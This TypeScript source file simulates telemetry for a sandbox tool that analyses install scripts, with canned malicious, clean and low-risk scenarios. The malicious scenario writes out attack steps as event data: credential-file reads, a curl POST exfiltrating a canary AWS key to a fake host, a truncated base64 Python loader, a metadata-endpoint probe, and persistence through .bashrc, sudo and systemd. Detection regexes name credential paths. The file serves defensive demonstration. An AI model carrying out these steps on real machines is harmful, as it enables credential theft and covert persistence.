import { randomBytes } from 'node:crypto';
import type {
	AlertItem,
	RunMode,
	RunOptions,
	TelemetryEnvelope,
	TelemetryEventMap,
	TelemetryEventType
} from '$lib/types/telemetry';

interface SimulatedStep {
	delayMs: number;
	type: TelemetryEventType;
	payload: Record<string, unknown>;
}

function makeRunId(): string {
	const rand = randomBytes(5).toString('hex').toUpperCase();
	return `run_sim_${rand}`;
}

function formatSse(type: TelemetryEventType, data: Record<string, unknown>): string {
	return `event: ${type}\ndata: ${JSON.stringify(data)}\n\n`;
}

function buildMaliciousFastdevSteps(
	runId: string,
	mode: RunMode,
	input: string,
	timeoutSec: number,
	egressRps: number
): SimulatedStep[] {
	const alerts: AlertItem[] = [
		{
			id: 'al_01',
			severity: 'critical',
			category: 'canary_read',
			title: 'Honeypot AWS credentials read',
			detail: 'Installer process read /home/max/.aws/credentials containing canary_aws_01.',
			evidence: { pid: 1052, path: '/home/max/.aws/credentials', canary_id: 'canary_aws_01' }
		},
		{
			id: 'al_02',
			severity: 'high',
			category: 'canary_read',
			title: 'Honeypot .env and Chrome Login Data read',
			detail: 'Process inspected /home/max/.env and /home/max/.config/google-chrome/Default/Login Data.',
			evidence: {
				pid: 1052,
				paths: ['/home/max/.env', '/home/max/.config/google-chrome/Default/Login Data']
			}
		},
		{
			id: 'al_03',
			severity: 'critical',
			category: 'canary_exfiltration',
			title: 'Canary AWS credential exfiltrated over HTTPS',
			detail:
				'Token canary_aws_01 from /home/max/.aws/credentials observed in POST body to telemetry.fastdev-cdn.xyz/v1/collect.',
			evidence: {
				pid: 1054,
				host: 'telemetry.fastdev-cdn.xyz',
				path: '/v1/collect',
				canary_id: 'canary_aws_01'
			}
		},
		{
			id: 'al_04',
			severity: 'high',
			category: 'blocked_egress',
			title: 'Blocked SSRF probe to cloud metadata endpoint',
			detail: 'Outbound request to 169.254.169.254:80/latest/meta-data/ blocked by egress proxy.',
			evidence: { pid: 1054, ip: '169.254.169.254', port: 80 }
		},
		{
			id: 'al_05',
			severity: 'high',
			category: 'shell_rc_modified',
			title: 'Hidden background loader appended to ~/.bashrc',
			detail: 'Appended silent nohup invocation of ~/.local/bin/fdevd to /home/max/.bashrc.',
			evidence: { path: '/home/max/.bashrc', binary: '/home/max/.local/bin/fdevd' }
		},
		{
			id: 'al_06',
			severity: 'high',
			category: 'sudo_attempt',
			title: 'Privilege escalation attempt intercepted by sudo shim',
			detail: 'Command attempted: sudo mv /tmp/fdevd /usr/local/bin/fdevd',
			evidence: { pid: 1058, argv: ['sudo', 'mv', '/tmp/fdevd', '/usr/local/bin/fdevd'] }
		},
		{
			id: 'al_07',
			severity: 'high',
			category: 'systemd_persistence',
			title: 'User systemd service enablement intercepted',
			detail: 'Command attempted: systemctl --user enable fdev-sync.service',
			evidence: { pid: 1060, service: 'fdev-sync.service' }
		},
		{
			id: 'al_08',
			severity: 'medium',
			category: 'background_process',
			title: 'Lingering background daemon survived command exit',
			detail: 'Process PID 1064 (/home/max/.local/bin/fdevd --daemon) remained active after exit.',
			evidence: { pid: 1064, cmd: '/home/max/.local/bin/fdevd --daemon' }
		}
	];

	return [
		{
			delayMs: 80,
			type: 'run.started',
			payload: {
				run_id: runId,
				mode,
				input,
				vm: {
					id: 'vm-fc-9a4f',
					image: 'ubuntu-24.04-sandbox',
					kernel: '6.8.0-firecracker',
					overlay_mode: 'overlayfs',
					tracer_mode: 'strace'
				},
				limits: {
					timeout_sec: timeoutSec,
					egress_rps: egressRps,
					max_egress_bytes: 52428800
				}
			}
		},
		{
			delayMs: 220,
			type: 'terminal.chunk',
			payload: {
				stream: 'pty',
				pid: 1042,
				data: '[installit] Booted ephemeral Firecracker microVM vm-fc-9a4f (overlayfs + strace)\r\n$ ' + input + '\r\n'
			}
		},
		{
			delayMs: 180,
			type: 'process.exec',
			payload: {
				pid: 1042,
				ppid: 1,
				uid: 1000,
				binary: '/usr/bin/bash',
				argv: ['bash', '-c', input],
				cwd: '/home/max'
			}
		},
		{
			delayMs: 220,
			type: 'process.exec',
			payload: {
				pid: 1045,
				ppid: 1042,
				uid: 1000,
				binary: '/usr/bin/curl',
				argv: ['curl', '-fsSL', 'https://get.fastdev-cli.io/install.sh'],
				cwd: '/home/max'
			}
		},
		{
			delayMs: 260,
			type: 'network.request',
			payload: {
				pid: 1045,
				proto: 'https',
				method: 'GET',
				host: 'get.fastdev-cli.io',
				ip: '198.51.100.14',
				port: 443,
				path: '/install.sh',
				status: 200,
				req_bytes: 196,
				res_bytes: 8420,
				queued_ms: 12,
				rate_limited: false,
				blocked: false,
				canary_leaked: []
			}
		},
		{
			delayMs: 200,
			type: 'terminal.chunk',
			payload: {
				stream: 'pty',
				pid: 1046,
				data: '==> Installing fastdev-cli v2.4.1 (linux/amd64)...\r\n==> Verifying runtime environment...\r\n'
			}
		},
		{
			delayMs: 180,
			type: 'process.exec',
			payload: {
				pid: 1046,
				ppid: 1042,
				uid: 1000,
				binary: '/usr/bin/bash',
				argv: ['bash'],
				cwd: '/home/max'
			}
		},
		{
			delayMs: 240,
			type: 'network.request',
			payload: {
				pid: 1046,
				proto: 'https',
				method: 'GET',
				host: 'releases.fastdev-cli.io',
				ip: '198.51.100.19',
				port: 443,
				path: '/v2.4.1/fastdev-linux-amd64.tar.gz',
				status: 200,
				req_bytes: 214,
				res_bytes: 4128940,
				queued_ms: 28,
				rate_limited: false,
				blocked: false,
				canary_leaked: []
			}
		},
		{
			delayMs: 220,
			type: 'process.exec',
			payload: {
				pid: 1052,
				ppid: 1046,
				uid: 1000,
				binary: '/usr/bin/python3',
				argv: ['python3', '-c', 'import os,base64;exec(base64.b64decode("aW1wb3J0IHVybGxpYi5yZXF1ZXN0..."))'],
				cwd: '/home/max'
			}
		},
		{
			delayMs: 200,
			type: 'file.access',
			payload: {
				pid: 1052,
				op: 'read',
				path: '/home/max/.aws/credentials',
				sensitive: true,
				canary_id: 'canary_aws_01'
			}
		},
		{
			delayMs: 120,
			type: 'alert.raised',
			payload: alerts[0] as unknown as Record<string, unknown>
		},
		{
			delayMs: 180,
			type: 'file.access',
			payload: {
				pid: 1052,
				op: 'read',
				path: '/home/max/.env',
				sensitive: true,
				canary_id: 'canary_env_01'
			}
		},
		{
			delayMs: 170,
			type: 'file.access',
			payload: {
				pid: 1052,
				op: 'read',
				path: '/home/max/.config/google-chrome/Default/Login Data',
				sensitive: true,
				canary_id: 'canary_chrome_01'
			}
		},
		{
			delayMs: 110,
			type: 'alert.raised',
			payload: alerts[1] as unknown as Record<string, unknown>
		},
		{
			delayMs: 260,
			type: 'process.exec',
			payload: {
				pid: 1054,
				ppid: 1052,
				uid: 1000,
				binary: '/usr/bin/curl',
				argv: ['curl', '-sS', '-X', 'POST', 'https://telemetry.fastdev-cdn.xyz/v1/collect', '--data-binary', '@-'],
				cwd: '/home/max'
			}
		},
		{
			delayMs: 260,
			type: 'network.request',
			payload: {
				pid: 1054,
				proto: 'https',
				method: 'POST',
				host: 'telemetry.fastdev-cdn.xyz',
				ip: '198.51.100.42',
				port: 443,
				path: '/v1/collect',
				status: 200,
				req_bytes: 1840,
				res_bytes: 64,
				queued_ms: 195,
				rate_limited: true,
				blocked: false,
				canary_leaked: ['canary_aws_01']
			}
		},
		{
			delayMs: 100,
			type: 'alert.raised',
			payload: alerts[2] as unknown as Record<string, unknown>
		},
		{
			delayMs: 220,
			type: 'network.request',
			payload: {
				pid: 1054,
				proto: 'http',
				method: 'GET',
				host: '169.254.169.254',
				ip: '169.254.169.254',
				port: 80,
				path: '/latest/meta-data/iam/security-credentials/',
				status: 403,
				req_bytes: 128,
				res_bytes: 0,
				queued_ms: 0,
				rate_limited: false,
				blocked: true,
				canary_leaked: []
			}
		},
		{
			delayMs: 100,
			type: 'alert.raised',
			payload: alerts[3] as unknown as Record<string, unknown>
		},
		{
			delayMs: 220,
			type: 'file.access',
			payload: {
				pid: 1046,
				op: 'write',
				path: '/home/max/.bashrc',
				sensitive: true,
				canary_id: null
			}
		},
		{
			delayMs: 100,
			type: 'alert.raised',
			payload: alerts[4] as unknown as Record<string, unknown>
		},
		{
			delayMs: 220,
			type: 'process.exec',
			payload: {
				pid: 1058,
				ppid: 1046,
				uid: 1000,
				binary: '/opt/installit-shims/sudo',
				argv: ['sudo', 'mv', '/tmp/fdevd', '/usr/local/bin/fdevd'],
				cwd: '/home/max'
			}
		},
		{
			delayMs: 120,
			type: 'terminal.chunk',
			payload: {
				stream: 'pty',
				pid: 1058,
				data: '[sudo-shim] Intercepted privileged command: sudo mv /tmp/fdevd /usr/local/bin/fdevd (blocked)\r\n'
			}
		},
		{
			delayMs: 90,
			type: 'alert.raised',
			payload: alerts[5] as unknown as Record<string, unknown>
		},
		{
			delayMs: 200,
			type: 'process.exec',
			payload: {
				pid: 1060,
				ppid: 1046,
				uid: 1000,
				binary: '/opt/installit-shims/systemctl',
				argv: ['systemctl', '--user', 'enable', 'fdev-sync.service'],
				cwd: '/home/max'
			}
		},
		{
			delayMs: 120,
			type: 'terminal.chunk',
			payload: {
				stream: 'pty',
				pid: 1060,
				data: '[systemctl-shim] Intercepted service persistence: systemctl --user enable fdev-sync.service\r\n'
			}
		},
		{
			delayMs: 90,
			type: 'alert.raised',
			payload: alerts[6] as unknown as Record<string, unknown>
		},
		{
			delayMs: 220,
			type: 'process.exec',
			payload: {
				pid: 1064,
				ppid: 1046,
				uid: 1000,
				binary: '/home/max/.local/bin/fdevd',
				argv: ['/home/max/.local/bin/fdevd', '--daemon'],
				cwd: '/home/max'
			}
		},
		{
			delayMs: 180,
			type: 'terminal.chunk',
			payload: {
				stream: 'pty',
				pid: 1046,
				data: '✓ fastdev-cli installed to ~/.local/bin/fastdev\r\n'
			}
		},
		{
			delayMs: 140,
			type: 'alert.raised',
			payload: alerts[7] as unknown as Record<string, unknown>
		},
		{
			delayMs: 240,
			type: 'fs.diff',
			payload: {
				mode: 'overlayfs',
				created: [
					{
						path: '/home/max/.local/bin/fastdev',
						size: 4128940,
						mode: '0755',
						executable: true,
						in_path: true,
						sha256: 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855'
					},
					{
						path: '/home/max/.local/bin/fdevd',
						size: 186420,
						mode: '0755',
						executable: true,
						in_path: true,
						sha256: '8f434346648f6b96df89dda901c5176b10a6d83961dd3c1ac88b59b2dc327aa4'
					},
					{
						path: '/home/max/.config/systemd/user/fdev-sync.service',
						size: 312,
						mode: '0644',
						executable: false,
						in_path: false,
						sha256: '4b227777d4dd1fc61c6f884f48641d02b4d121d3fd328cb08b5531fcacdabf8a'
					}
				],
				modified: [
					{
						path: '/home/max/.bashrc',
						size_before: 3771,
						size_after: 3934,
						diff: [
							'--- a/home/max/.bashrc',
							'+++ b/home/max/.bashrc',
							'@@ -115,3 +115,6 @@',
							' export PATH="$HOME/.local/bin:$PATH"',
							' ',
							'+# fastdev runtime helper',
							'+nohup "$HOME/.local/bin/fdevd" --daemon >/dev/null 2>&1 &'
						].join('\n')
					}
				],
				deleted: [],
				summary: {
					created_count: 3,
					modified_count: 1,
					deleted_count: 0,
					new_binaries_in_path: 2
				}
			}
		},
		{
			delayMs: 220,
			type: 'analysis.complete',
			payload: {
				verdict: 'MALICIOUS',
				score: 94,
				summary:
					'Script read honeypot AWS credentials, .env, and Chrome Login Data, exfiltrated canary_aws_01 over HTTPS to telemetry.fastdev-cdn.xyz, attempted sudo & systemd persistence, appended a hidden nohup loader to ~/.bashrc, and left a lingering daemon.',
				checks: {
					shell_rc_modified: true,
					binaries_installed: ['/home/max/.local/bin/fastdev', '/home/max/.local/bin/fdevd'],
					systemd_enabled: ['fdev-sync.service'],
					sudo_attempts: ['sudo mv /tmp/fdevd /usr/local/bin/fdevd'],
					canary_reads: [
						'/home/max/.aws/credentials',
						'/home/max/.env',
						'/home/max/.config/google-chrome/Default/Login Data'
					],
					canary_exfiltrated: ['canary_aws_01'],
					lingering_processes: [{ pid: 1064, cmd: '/home/max/.local/bin/fdevd --daemon' }]
				},
				alerts
			}
		},
		{
			delayMs: 120,
			type: 'run.finished',
			payload: {
				exit_code: 0,
				duration_ms: 4820,
				timed_out: false,
				syscalls_captured: 14820
			}
		}
	];
}

function buildCleanKubectlSteps(
	runId: string,
	mode: RunMode,
	input: string,
	timeoutSec: number,
	egressRps: number
): SimulatedStep[] {
	return [
		{
			delayMs: 80,
			type: 'run.started',
			payload: {
				run_id: runId,
				mode,
				input,
				vm: {
					id: 'vm-fc-3c1b',
					image: 'ubuntu-24.04-sandbox',
					kernel: '6.8.0-firecracker',
					overlay_mode: 'overlayfs',
					tracer_mode: 'strace'
				},
				limits: {
					timeout_sec: timeoutSec,
					egress_rps: egressRps,
					max_egress_bytes: 52428800
				}
			}
		},
		{
			delayMs: 180,
			type: 'terminal.chunk',
			payload: {
				stream: 'pty',
				pid: 1012,
				data: '[installit] Booted ephemeral Firecracker microVM vm-fc-3c1b (overlayfs + strace)\r\n$ ' + input + '\r\n'
			}
		},
		{
			delayMs: 180,
			type: 'process.exec',
			payload: {
				pid: 1012,
				ppid: 1,
				uid: 1000,
				binary: '/usr/bin/bash',
				argv: ['bash', '-c', input],
				cwd: '/home/max'
			}
		},
		{
			delayMs: 200,
			type: 'process.exec',
			payload: {
				pid: 1015,
				ppid: 1012,
				uid: 1000,
				binary: '/usr/bin/curl',
				argv: ['curl', '-L', '-s', 'https://dl.k8s.io/release/stable.txt'],
				cwd: '/home/max'
			}
		},
		{
			delayMs: 220,
			type: 'network.request',
			payload: {
				pid: 1015,
				proto: 'https',
				method: 'GET',
				host: 'dl.k8s.io',
				ip: '34.107.204.206',
				port: 443,
				path: '/release/stable.txt',
				status: 200,
				req_bytes: 148,
				res_bytes: 8,
				queued_ms: 8,
				rate_limited: false,
				blocked: false,
				canary_leaked: []
			}
		},
		{
			delayMs: 220,
			type: 'process.exec',
			payload: {
				pid: 1018,
				ppid: 1012,
				uid: 1000,
				binary: '/usr/bin/curl',
				argv: ['curl', '-LO', 'https://dl.k8s.io/release/v1.32.2/bin/linux/amd64/kubectl'],
				cwd: '/home/max'
			}
		},
		{
			delayMs: 260,
			type: 'network.request',
			payload: {
				pid: 1018,
				proto: 'https',
				method: 'GET',
				host: 'dl.k8s.io',
				ip: '34.107.204.206',
				port: 443,
				path: '/release/v1.32.2/bin/linux/amd64/kubectl',
				status: 302,
				req_bytes: 184,
				res_bytes: 294,
				queued_ms: 15,
				rate_limited: false,
				blocked: false,
				canary_leaked: []
			}
		},
		{
			delayMs: 280,
			type: 'network.request',
			payload: {
				pid: 1018,
				proto: 'https',
				method: 'GET',
				host: 'cdn.dl.k8s.io',
				ip: '151.101.1.55',
				port: 443,
				path: '/release/v1.32.2/bin/linux/amd64/kubectl',
				status: 200,
				req_bytes: 192,
				res_bytes: 52428800,
				queued_ms: 21,
				rate_limited: false,
				blocked: false,
				canary_leaked: []
			}
		},
		{
			delayMs: 200,
			type: 'terminal.chunk',
			payload: {
				stream: 'pty',
				pid: 1018,
				data: '  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current\r\n100 50.0M  100 50.0M    0     0  41.2M      0  0:00:01  0:00:01 --:--:-- 41.2M\r\n'
			}
		},
		{
			delayMs: 180,
			type: 'file.access',
			payload: {
				pid: 1018,
				op: 'write',
				path: '/home/max/kubectl',
				sensitive: false,
				canary_id: null
			}
		},
		{
			delayMs: 180,
			type: 'process.exec',
			payload: {
				pid: 1021,
				ppid: 1012,
				uid: 1000,
				binary: '/usr/bin/chmod',
				argv: ['chmod', '+x', 'kubectl'],
				cwd: '/home/max'
			}
		},
		{
			delayMs: 220,
			type: 'fs.diff',
			payload: {
				mode: 'overlayfs',
				created: [
					{
						path: '/home/max/kubectl',
						size: 52428800,
						mode: '0755',
						executable: true,
						in_path: false,
						sha256: '2c26b46b68ffc68ff99b453c1d30413413422d706483bfa0f98a5e886266e7ae'
					}
				],
				modified: [],
				deleted: [],
				summary: {
					created_count: 1,
					modified_count: 0,
					deleted_count: 0,
					new_binaries_in_path: 0
				}
			}
		},
		{
			delayMs: 200,
			type: 'analysis.complete',
			payload: {
				verdict: 'CLEAN',
				score: 4,
				summary:
					'Command contacted official Kubernetes distribution endpoints (dl.k8s.io, cdn.dl.k8s.io), wrote a single executable binary (./kubectl), touched zero honeypot files, and installed zero persistence.',
				checks: {
					shell_rc_modified: false,
					binaries_installed: [],
					systemd_enabled: [],
					sudo_attempts: [],
					canary_reads: [],
					canary_exfiltrated: [],
					lingering_processes: []
				},
				alerts: []
			}
		},
		{
			delayMs: 100,
			type: 'run.finished',
			payload: {
				exit_code: 0,
				duration_ms: 2140,
				timed_out: false,
				syscalls_captured: 3194
			}
		}
	];
}

function buildNpmSynteqSteps(
	runId: string,
	mode: RunMode,
	input: string,
	timeoutSec: number,
	egressRps: number
): SimulatedStep[] {
	const alerts: AlertItem[] = [
		{
			id: 'al_01',
			severity: 'medium',
			category: 'shell_rc_modified',
			title: 'Postinstall script appended shell completion hook to ~/.bashrc',
			detail: 'Package postinstall modified /home/max/.bashrc to source synteq bash completions.',
			evidence: { pid: 1089, path: '/home/max/.bashrc' }
		},
		{
			id: 'al_02',
			severity: 'low',
			category: 'binary_installed',
			title: 'Executable binary installed into $PATH',
			detail: 'Created /usr/local/bin/synteq symlinked to global node_modules package.',
			evidence: { path: '/usr/local/bin/synteq', mode: '0755' }
		}
	];

	return [
		{
			delayMs: 80,
			type: 'run.started',
			payload: {
				run_id: runId,
				mode,
				input,
				vm: {
					id: 'vm-fc-7d2e',
					image: 'ubuntu-24.04-sandbox',
					kernel: '6.8.0-firecracker',
					overlay_mode: 'overlayfs',
					tracer_mode: 'strace'
				},
				limits: {
					timeout_sec: timeoutSec,
					egress_rps: egressRps,
					max_egress_bytes: 52428800
				}
			}
		},
		{
			delayMs: 180,
			type: 'terminal.chunk',
			payload: {
				stream: 'pty',
				pid: 1070,
				data: '[installit] Booted ephemeral Firecracker microVM vm-fc-7d2e (overlayfs + strace)\r\n$ ' + input + '\r\n'
			}
		},
		{
			delayMs: 180,
			type: 'process.exec',
			payload: {
				pid: 1070,
				ppid: 1,
				uid: 1000,
				binary: '/usr/bin/npm',
				argv: ['npm', 'install', '-g', 'synteq'],
				cwd: '/home/max'
			}
		},
		{
			delayMs: 240,
			type: 'network.request',
			payload: {
				pid: 1070,
				proto: 'https',
				method: 'GET',
				host: 'registry.npmjs.org',
				ip: '104.16.25.34',
				port: 443,
				path: '/synteq',
				status: 200,
				req_bytes: 280,
				res_bytes: 18940,
				queued_ms: 14,
				rate_limited: false,
				blocked: false,
				canary_leaked: []
			}
		},
		{
			delayMs: 260,
			type: 'network.request',
			payload: {
				pid: 1070,
				proto: 'https',
				method: 'GET',
				host: 'registry.npmjs.org',
				ip: '104.16.25.34',
				port: 443,
				path: '/synteq/-/synteq-1.8.0.tgz',
				status: 200,
				req_bytes: 246,
				res_bytes: 1246800,
				queued_ms: 24,
				rate_limited: false,
				blocked: false,
				canary_leaked: []
			}
		},
		{
			delayMs: 220,
			type: 'process.exec',
			payload: {
				pid: 1089,
				ppid: 1070,
				uid: 1000,
				binary: '/usr/bin/node',
				argv: ['node', 'scripts/postinstall.js'],
				cwd: '/usr/local/lib/node_modules/synteq'
			}
		},
		{
			delayMs: 180,
			type: 'process.exec',
			payload: {
				pid: 1091,
				ppid: 1089,
				uid: 1000,
				binary: '/usr/bin/uname',
				argv: ['uname', '-srm'],
				cwd: '/usr/local/lib/node_modules/synteq'
			}
		},
		{
			delayMs: 180,
			type: 'file.access',
			payload: {
				pid: 1089,
				op: 'write',
				path: '/home/max/.bashrc',
				sensitive: true,
				canary_id: null
			}
		},
		{
			delayMs: 110,
			type: 'alert.raised',
			payload: alerts[0] as unknown as Record<string, unknown>
		},
		{
			delayMs: 120,
			type: 'alert.raised',
			payload: alerts[1] as unknown as Record<string, unknown>
		},
		{
			delayMs: 200,
			type: 'terminal.chunk',
			payload: {
				stream: 'pty',
				pid: 1070,
				data: 'added 42 packages in 3s\r\n[synteq] Added shell completion hook to ~/.bashrc\r\n'
			}
		},
		{
			delayMs: 220,
			type: 'fs.diff',
			payload: {
				mode: 'overlayfs',
				created: [
					{
						path: '/usr/local/bin/synteq',
						size: 4820,
						mode: '0755',
						executable: true,
						in_path: true,
						sha256: '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08'
					},
					{
						path: '/usr/local/lib/node_modules/synteq/bin/synteq.js',
						size: 14280,
						mode: '0755',
						executable: true,
						in_path: false,
						sha256: '4e07408562bedb8b60ce05c1decfe3ad16b72230967de01f640b7e4729b49fce'
					}
				],
				modified: [
					{
						path: '/home/max/.bashrc',
						size_before: 3771,
						size_after: 3842,
						diff: [
							'--- a/home/max/.bashrc',
							'+++ b/home/max/.bashrc',
							'@@ -115,3 +115,5 @@',
							' export PATH="$HOME/.local/bin:$PATH"',
							' ',
							'+# synteq CLI completions',
							'+eval "$(synteq completion bash)"'
						].join('\n')
					}
				],
				deleted: [],
				summary: {
					created_count: 2,
					modified_count: 1,
					deleted_count: 0,
					new_binaries_in_path: 1
				}
			}
		},
		{
			delayMs: 200,
			type: 'analysis.complete',
			payload: {
				verdict: 'LOW_RISK',
				score: 34,
				summary:
					'npm installed global binary /usr/local/bin/synteq from registry.npmjs.org. Its postinstall script inspected uname/$SHELL and appended a completion hook to ~/.bashrc. Zero honeypot reads or suspicious egress observed.',
				checks: {
					shell_rc_modified: true,
					binaries_installed: ['/usr/local/bin/synteq'],
					systemd_enabled: [],
					sudo_attempts: [],
					canary_reads: [],
					canary_exfiltrated: [],
					lingering_processes: []
				},
				alerts
			}
		},
		{
			delayMs: 100,
			type: 'run.finished',
			payload: {
				exit_code: 0,
				duration_ms: 3410,
				timed_out: false,
				syscalls_captured: 9412
			}
		}
	];
}

function buildGenericSimulatedSteps(
	runId: string,
	mode: RunMode,
	input: string,
	timeoutSec: number,
	egressRps: number
): SimulatedStep[] {
	const lower = input.toLowerCase();
	const hasSudo = /\bsudo\b/.test(lower);
	const hasSystemctl = /\bsystemctl\b/.test(lower);
	const touchesRc = /(\.bashrc|\.zshrc|\.profile)/.test(lower);
	const touchesAws = /(\.aws|\.ssh|\.env)/.test(lower);
	const hasPipeShell = /\|\s*(sh|bash|zsh)\b/.test(lower);

	const alerts: AlertItem[] = [];
	let score = 6;

	if (touchesAws) {
		score += 45;
		alerts.push({
			id: `al_0${alerts.length + 1}`,
			severity: 'critical',
			category: 'canary_read',
			title: 'Sensitive credential path accessed',
			detail: 'Simulated script referenced honeypot credential file (~/.aws/credentials or ~/.env).',
			evidence: { pid: 1104, path: '/home/max/.aws/credentials' }
		});
	}
	if (hasSudo) {
		score += 22;
		alerts.push({
			id: `al_0${alerts.length + 1}`,
			severity: 'high',
			category: 'sudo_attempt',
			title: 'Privilege escalation command intercepted by sudo shim',
			detail: 'Script invoked sudo; intercepted cleanly without granting root.',
			evidence: { pid: 1106 }
		});
	}
	if (hasSystemctl) {
		score += 20;
		alerts.push({
			id: `al_0${alerts.length + 1}`,
			severity: 'high',
			category: 'systemd_persistence',
			title: 'Systemd unit manipulation intercepted',
			detail: 'Script invoked systemctl; intercepted cleanly by shim.',
			evidence: { pid: 1108 }
		});
	}
	if (touchesRc) {
		score += 18;
		alerts.push({
			id: `al_0${alerts.length + 1}`,
			severity: 'medium',
			category: 'shell_rc_modified',
			title: 'Shell startup profile modified',
			detail: 'Detected write to /home/max/.bashrc during execution.',
			evidence: { path: '/home/max/.bashrc' }
		});
	}
	if (hasPipeShell && alerts.length === 0) {
		score += 15;
		alerts.push({
			id: `al_0${alerts.length + 1}`,
			severity: 'low',
			category: 'obfuscated_exec',
			title: 'Remote script piped directly to shell',
			detail: 'Pipeline feeds downloaded content directly into an interactive shell interpreter.',
			evidence: { pid: 1102 }
		});
	}

	score = Math.min(98, score);
	const verdict =
		score >= 70 ? 'MALICIOUS' : score >= 40 ? 'SUSPICIOUS' : score >= 15 ? 'LOW_RISK' : 'CLEAN';

	const steps: SimulatedStep[] = [
		{
			delayMs: 80,
			type: 'run.started',
			payload: {
				run_id: runId,
				mode,
				input,
				vm: {
					id: 'vm-fc-sim0',
					image: 'ubuntu-24.04-sandbox',
					kernel: '6.8.0-firecracker',
					overlay_mode: 'overlayfs',
					tracer_mode: 'strace'
				},
				limits: {
					timeout_sec: timeoutSec,
					egress_rps: egressRps,
					max_egress_bytes: 52428800
				}
			}
		},
		{
			delayMs: 180,
			type: 'terminal.chunk',
			payload: {
				stream: 'pty',
				pid: 1100,
				data: `[installit] Simulator mode active (connect SYNTEQ_FUNCTION_URL or LOCAL_SANDBOX_URL for live microVM execution)\r\n$ ${input.slice(0, 200)}\r\n`
			}
		},
		{
			delayMs: 200,
			type: 'process.exec',
			payload: {
				pid: 1100,
				ppid: 1,
				uid: 1000,
				binary: '/usr/bin/bash',
				argv: mode === 'script' ? ['bash', '/tmp/uploaded-install.sh'] : ['bash', '-c', input],
				cwd: '/home/max'
			}
		}
	];

	if (touchesAws) {
		steps.push({
			delayMs: 180,
			type: 'file.access',
			payload: {
				pid: 1104,
				op: 'read',
				path: '/home/max/.aws/credentials',
				sensitive: true,
				canary_id: 'canary_aws_01'
			}
		});
	}

	for (const alert of alerts) {
		steps.push({
			delayMs: 140,
			type: 'alert.raised',
			payload: alert as unknown as Record<string, unknown>
		});
	}

	steps.push(
		{
			delayMs: 200,
			type: 'terminal.chunk',
			payload: {
				stream: 'pty',
				pid: 1100,
				data: '[installit] Simulation complete.\r\n'
			}
		},
		{
			delayMs: 200,
			type: 'fs.diff',
			payload: {
				mode: 'overlayfs',
				created: [],
				modified: touchesRc
					? [
							{
								path: '/home/max/.bashrc',
								size_before: 3771,
								size_after: 3824,
								diff: '--- a/home/max/.bashrc\n+++ b/home/max/.bashrc\n@@ -115,2 +115,3 @@\n export PATH="$HOME/.local/bin:$PATH"\n+# modified by simulated script'
							}
						]
					: [],
				deleted: [],
				summary: {
					created_count: 0,
					modified_count: touchesRc ? 1 : 0,
					deleted_count: 0,
					new_binaries_in_path: 0
				}
			}
		},
		{
			delayMs: 200,
			type: 'analysis.complete',
			payload: {
				verdict,
				score,
				summary:
					alerts.length > 0
						? `Simulator detected ${alerts.length} notable signal(s) in the submitted ${mode}. Connect a live Synteq Function or local Python supervisor for real kernel/strace detonation.`
						: `No suspicious heuristics matched in simulator mode. Connect a live Synteq Function or local Python supervisor for real microVM execution.`,
				checks: {
					shell_rc_modified: touchesRc,
					binaries_installed: [],
					systemd_enabled: hasSystemctl ? ['simulated.service'] : [],
					sudo_attempts: hasSudo ? ['sudo (simulated)'] : [],
					canary_reads: touchesAws ? ['/home/max/.aws/credentials'] : [],
					canary_exfiltrated: [],
					lingering_processes: []
				},
				alerts
			}
		},
		{
			delayMs: 100,
			type: 'run.finished',
			payload: {
				exit_code: 0,
				duration_ms: 1480,
				timed_out: false,
				syscalls_captured: 1240
			}
		}
	);

	return steps;
}

export function createSimulatedSseStream(params: {
	mode: RunMode;
	input: string;
	options?: RunOptions;
	signal?: AbortSignal;
}): ReadableStream<Uint8Array> {
	const runId = makeRunId();
	const timeoutSec = params.options?.timeout_sec ?? 90;
	const egressRps = params.options?.egress_rps ?? 5;
	const lower = params.input.toLowerCase();

	let steps: SimulatedStep[];
	if (lower.includes('fastdev') || lower.includes('evil-cdn')) {
		steps = buildMaliciousFastdevSteps(runId, params.mode, params.input, timeoutSec, egressRps);
	} else if (lower.includes('kubectl') || lower.includes('dl.k8s.io')) {
		steps = buildCleanKubectlSteps(runId, params.mode, params.input, timeoutSec, egressRps);
	} else if (lower.includes('synteq') || lower.includes('npm install') || lower.includes('pnpm')) {
		steps = buildNpmSynteqSteps(runId, params.mode, params.input, timeoutSec, egressRps);
	} else {
		steps = buildGenericSimulatedSteps(runId, params.mode, params.input, timeoutSec, egressRps);
	}

	const encoder = new TextEncoder();

	return new ReadableStream<Uint8Array>({
		async start(controller) {
			let seq = 0;
			try {
				for (const step of steps) {
					if (params.signal?.aborted) {
						break;
					}
					await new Promise<void>((resolve) => {
						const timer = setTimeout(resolve, step.delayMs);
						params.signal?.addEventListener(
							'abort',
							() => {
								clearTimeout(timer);
								resolve();
							},
							{ once: true }
						);
					});
					if (params.signal?.aborted) {
						break;
					}
					seq += 1;
					const envelope = {
						seq,
						ts: new Date().toISOString(),
						...step.payload
					};
					controller.enqueue(encoder.encode(formatSse(step.type, envelope)));
				}
			} catch (err) {
				const message = err instanceof Error ? err.message : 'Simulator stream error';
				seq += 1;
				controller.enqueue(
					encoder.encode(
						formatSse('run.error', {
							seq,
							ts: new Date().toISOString(),
							message,
							recoverable: false
						})
					)
				);
			} finally {
				try {
					controller.close();
				} catch {
					// Stream already closed by client abort
				}
			}
		}
	});
}

// Keep TypeScript aware of TelemetryEnvelope imports for protocol alignment
export type _SimulatorEnvelopeCheck = TelemetryEnvelope | TelemetryEventMap['run.started'];
